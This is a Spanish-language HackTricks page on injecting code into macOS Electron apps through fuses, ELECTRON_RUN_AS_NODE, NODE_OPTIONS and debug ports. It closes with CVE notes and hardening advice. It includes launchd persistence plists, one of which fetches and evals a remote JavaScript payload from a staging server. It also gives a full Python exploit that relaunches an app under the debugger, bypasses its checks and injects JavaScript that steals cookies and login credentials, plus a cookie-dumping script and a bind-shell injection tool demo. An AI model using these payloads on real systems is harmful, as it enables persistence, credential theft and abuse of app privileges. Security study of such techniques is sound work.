# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Inyección en aplicaciones Electron de macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Información básica

Si no sabes qué es Electron, puedes encontrar [**mucha información aquí**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Pero por ahora, basta con saber que Electron ejecuta **node**.\
Y node tiene algunos **parámetros** y **variables de entorno** que se pueden usar para **hacer que ejecute otro código** , aparte del archivo indicado.

Para conocer el requisito de escritura local multiplataforma y las rutas de las instantáneas de ASAR/V8, consulta [Inyección de código local en Electron y manipulación de instantáneas](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Fusibles de Electron

[**Fusibles de Electron**](https://www.electronjs.org/docs/latest/tutorial/fuses) son ajustes de compilación del binario de Electron. Controlan las funciones opcionales en tiempo de ejecución y la carga del código de la aplicación. Su protección depende de la configuración de la aplicación empaquetada.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: Si se desactiva, impide usar la variable de entorno **`ELECTRON_RUN_AS_NODE`** para inyectar código.
- **`EnableNodeCliInspectArguments`**: Si se desactiva, no se tendrán en cuenta parámetros como `--inspect` y `--inspect-brk`. Así se evita esta forma de inyectar código.
- **`EnableEmbeddedAsarIntegrityValidation`**: habilita la **validación en tiempo de ejecución de Electron** de `app.asar`; no comprueba la firma de macOS del archivo. Electron verifica su encabezado con el hash proporcionado durante el empaquetado y se cierra si falta el hash esperado o no coincide.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: restringe la resolución del punto de entrada de la aplicación a **`app.asar`**, eliminando las alternativas **`app`** y **`default_app.asar`** . Combinado con la integridad de ASAR, esto protege la ruta de búsqueda del código de la aplicación. No garantiza la protección frente a todos los mecanismos de carga de código en tiempo de ejecución.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: Si está habilitado, el proceso del navegador usa el archivo llamado `browser_v8_context_snapshot.bin` para su instantánea de V8.

Otro fusible interesante que no impedirá la inyección de código es:

- **EnableCookieEncryption**: Si está habilitado, el almacén de cookies del disco se cifra mediante claves criptográficas del sistema operativo.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Comprobar los fusibles de Electron

Puedes **comprobar estos indicadores** desde una aplicación con:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Modificar los fusibles de Electron

Como se menciona en la [**documentación**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), la configuración de los **fusibles de Electron** se encuentra dentro del **binario de Electron** , que contiene en algún lugar la cadena **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**.<sup>[[1]](#references)</sup>

En las aplicaciones de macOS, normalmente está en `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Puedes cargar este archivo en [https://hexed.it/](https://hexed.it/) y buscar la cadena anterior. Después de esta cadena puedes ver en ASCII un número «0» o «1» que indica si cada fusible está deshabilitado o habilitado. Solo tienes que modificar el código hexadecimal (`0x30` es `0` y `0x31` es `1`) para **modificar los valores de los fusibles**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Ten en cuenta que, si intentas **sobrescribir** el **binario de `Electron Framework`** dentro de una aplicación con estos bytes modificados, la aplicación no se ejecutará.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>Ejecución remota de código mediante la incorporación de código a aplicaciones Electron

Puede haber **archivos JS/HTML externos** que utilice una aplicación Electron, por lo que un atacante podría inyectar código en ellos; su firma no se comprobaría y se podría ejecutar código arbitrario en el contexto de la aplicación.

> [!CAUTION]
> Sin embargo, por el momento hay dos limitaciones:
>
> - El permiso **`kTCCServiceSystemPolicyAppBundles`** es **necesario** para modificar una aplicación, por lo que, de forma predeterminada, esto ya no es posible.
> - **`EnableEmbeddedAsarIntegrityValidation`** y **`OnlyLoadAppFromAsar`** son ajustes del **binario de Electron**, no propiedades del archivo ASAR. Ambos están **deshabilitados de forma predeterminada** en Electron. El editor de la aplicación debe habilitarlos durante el empaquetado; comprueba la compilación real en lugar de dar por hecho que están habilitados.<sup>[[1]](#references)</sup>
>
> lo que complica (o imposibilita) esta vía de ataque.

Ten en cuenta que es posible eludir el requisito de **`kTCCServiceSystemPolicyAppBundles`** copiando la aplicación a otro directorio (como **`/tmp`**) y cambiando el nombre de la carpeta **`app.app/Contents`** por **`app.app/NotCon`**, **modificando** el archivo **asar** con tu código **malicioso** , cambiándole el nombre de nuevo a **`app.app/Contents`** y ejecutándolo.<sup>[[5]](#references)</sup>

Puedes desempaquetar el código del archivo asar con:

```bash
npx asar extract app.asar app-decomp
```

Y volver a empaquetarlo después de modificarlo con:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>Ejecución remota de código con ELECTRON_RUN_AS_NODE

Según [**la documentación**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), si se establece esta variable de entorno, el proceso se iniciará como un proceso normal de Node.js.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Si el fusible **`RunAsNode`** está deshabilitado, se ignorará la variable de entorno **`ELECTRON_RUN_AS_NODE`** y esto no funcionará.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Inyección desde el plist de la aplicación

Como [**se propone aquí**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), podrías abusar de esta variable de entorno en un plist para mantener la persistencia:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>Ejecución remota de código con `NODE_OPTIONS`

Puedes guardar la carga útil en otro archivo y ejecutarla:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Si el fusible **`EnableNodeOptionsEnvironmentVariable`** está **deshabilitado**, la aplicación **ignorará** la variable de entorno **NODE_OPTIONS** al iniciarse, a menos que se establezca la variable de entorno **`ELECTRON_RUN_AS_NODE`** , que también se **ignorará** si el fusible **`RunAsNode`** está deshabilitado.
>
> Si no estableces **`ELECTRON_RUN_AS_NODE`** , verás el **error**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Inyección desde el plist de la aplicación

Podrías abusar de esta variable de entorno en un plist para mantener la persistencia añadiendo estas claves:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE mediante inspección

Según [**esto**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), si ejecutas una aplicación Electron con opciones como **`--inspect`**, **`--inspect-brk`** y **`--remote-debugging-port`**, se **abrirá un puerto de depuración** al que podrás conectarte (por ejemplo, desde Chrome en `chrome://inspect`) y podrás **inyectar código en él** o incluso iniciar nuevos procesos.<sup>[[7]](#references)</sup>\
Por ejemplo:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

En [**esta entrada de blog**](https://hackerone.com/reports/1274695), se aprovecha esta depuración para hacer que Chrome sin interfaz **descargue archivos arbitrarios en ubicaciones arbitrarias**.<sup>[[8]](#references)</sup>

> [!TIP]
> Si una aplicación tiene su propio método para comprobar si están definidas variables de entorno o parámetros como `--inspect`, puedes intentar **eludirlo** durante la ejecución usando el argumento `--inspect-brk`, que **detendrá la ejecución** al inicio de la aplicación y permitirá ejecutar una técnica para eludir la protección (por ejemplo, sobrescribiendo los argumentos o las variables de entorno del proceso actual).

Lo siguiente fue un exploit que, al monitorizar y ejecutar la aplicación con el parámetro `--inspect-brk`, permitía eludir la protección personalizada que tenía (sobrescribiendo los parámetros del proceso para eliminar `--inspect-brk`) y, a continuación, inyectar una carga útil de JS para volcar las cookies y credenciales de la aplicación:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Si la fuse **`EnableNodeCliInspectArguments`** está desactivada, la aplicación **ignorará los parámetros de Node** (como `--inspect`) al iniciarse, a menos que se defina la variable de entorno **`ELECTRON_RUN_AS_NODE`** , que también se **ignorará** si la fuse **`RunAsNode`** está desactivada.
>
> Sin embargo, aún podrías usar el **parámetro de Electron `--remote-debugging-port=9229`** , pero la carga útil anterior no funcionará para ejecutar otros procesos.

Con el parámetro **`--remote-debugging-port=9222`** es posible robar cierta información de la aplicación Electron, como el **historial** (mediante solicitudes GET) o las **cookies** del navegador (ya que se **descifran** dentro del navegador y hay un **endpoint JSON** que las proporciona).

Puedes aprender a hacerlo [**aquí**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) y [**aquí**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f) y usar la herramienta automática [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) o un script sencillo como:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Inyección desde el plist de la aplicación

Podrías abusar de esta variable de entorno en un plist para mantener la persistencia añadiendo estas claves:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Eludir TCC abusando de versiones antiguas

> [!TIP]
> El demonio TCC de macOS no comprueba la versión ejecutada de la aplicación. Así que, si **no puedes inyectar código en una aplicación Electron** con ninguna de las técnicas anteriores, podrías descargar una versión anterior de la aplicación e inyectar código en ella, ya que seguirá obteniendo los privilegios de TCC (a menos que lo impida Trust Cache).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Ejecutar código que no sea JS

Las técnicas anteriores te permitirán ejecutar **código JS dentro del proceso de la aplicación Electron**. Sin embargo, recuerda que los **procesos secundarios se ejecutan con el mismo perfil de sandbox** que la aplicación principal y **heredan sus permisos de TCC**.\
Por lo tanto, si quieres abusar de los derechos para acceder, por ejemplo, a la cámara o al micrófono, simplemente podrías **ejecutar otro binario desde el proceso**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Vulnerabilidades destacadas de Electron para macOS (2023-2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402: omisión de la comprobación de integridad de ASAR

Electron ≤22.3.23 y varias versiones preliminares de la 23 a la 27 permitían que un atacante con acceso de escritura a la carpeta `.app/Contents/Resources` eludiera los fusibles `embeddedAsarIntegrityValidation` **y** `onlyLoadAppFromAsar`. El error consistía en una *confusión del tipo de archivo* en el comprobador de integridad, que permitía cargar un **directorio preparado llamado `app.asar`** en lugar del archivo validado; así, cualquier código JavaScript ubicado en ese directorio se ejecutaba al iniciar la aplicación. Por lo tanto, incluso los proveedores que habían seguido las recomendaciones de refuerzo de seguridad y habilitado ambos fusibles seguían siendo vulnerables en macOS.<sup>[[3]](#references)</sup>

Versiones de Electron con la corrección: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** y **27.0.0-alpha.7**. Los atacantes que encuentren una aplicación que ejecute una versión antigua pueden sobrescribir `Contents/Resources/app.asar` con su propio directorio para ejecutar código con los permisos de TCC de la aplicación.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Grupo de CVE de 2024 relacionado con “RunAsNode” / “enableNodeCliInspectArguments”

En enero de 2024, una serie de CVE (CVE-2024-23738 a CVE-2024-23743) puso de manifiesto que muchas aplicaciones Electron se distribuyen con los fusibles **RunAsNode** y **EnableNodeCliInspectArguments** aún habilitados. Por lo tanto, un atacante local puede volver a iniciar el programa con la variable de entorno `ELECTRON_RUN_AS_NODE=1` o con opciones como `--inspect-brk` para convertirlo en un proceso Node.js *genérico* y heredar todos los permisos de sandbox y TCC de la aplicación.<sup>[[4]](#references)</sup>

Aunque el equipo de Electron cuestionó la clasificación de “crítica” y señaló que el atacante ya necesita poder ejecutar código localmente, el problema sigue siendo valioso durante la fase posterior a la explotación porque convierte cualquier paquete vulnerable de Electron en un binario que *aprovecha los recursos del sistema* y que, por ejemplo, puede leer Contactos, Fotos u otros recursos confidenciales a los que la aplicación de escritorio ya tenía acceso.<sup>[[4]](#references)</sup>

Recomendaciones de seguridad de los responsables de Electron:<sup>[[4]](#references)</sup>

* Deshabilita los fusibles `RunAsNode` y `EnableNodeCliInspectArguments` en las versiones de producción.
* Si tu aplicación necesita legítimamente un proceso auxiliar de Node.js, usa la API más reciente **UtilityProcess** en lugar de volver a habilitar esos fusibles. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Inyección automática

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

La herramienta [**electroniz3r**](https://github.com/r3ggi/electroniz3r) puede usarse fácilmente para **encontrar aplicaciones Electron vulnerables** instaladas e inyectarles código. Esta herramienta intentará usar la técnica **`--inspect`** :<sup>[[5]](#references)</sup>

Tienes que compilarla tú mismo y puedes usarla así:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki se diseñó para instalar puertas traseras en aplicaciones Electron mediante el reemplazo de sus archivos JavaScript por los archivos JavaScript de comando y control de Loki.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Fusibles de Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Inyección en macOS mediante frameworks de terceros - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Elusión de la integridad de ASAR mediante confusión de tipos de archivo (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Declaración sobre las CVE de «runAsNode» - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - Electronizando la privacidad de macOS: una nueva arma en tu arsenal de red team - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Variables de entorno | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Por qué las aplicaciones de Electron no pueden guardar tus secretos de forma confidencial: opción --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [Informe de HackerOne n.º 1274695: se abusó de la depuración de Electron para descargar archivos arbitrarios](https://hackerone.com/reports/1274695)
- [9] [Manos en el tarro de las galletas: extracción de cookies con el puerto de depuración remota de Chromium - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Depuración de fallos al extraer cookies con el depurador remoto de Chromium - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [Integridad de ASAR - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
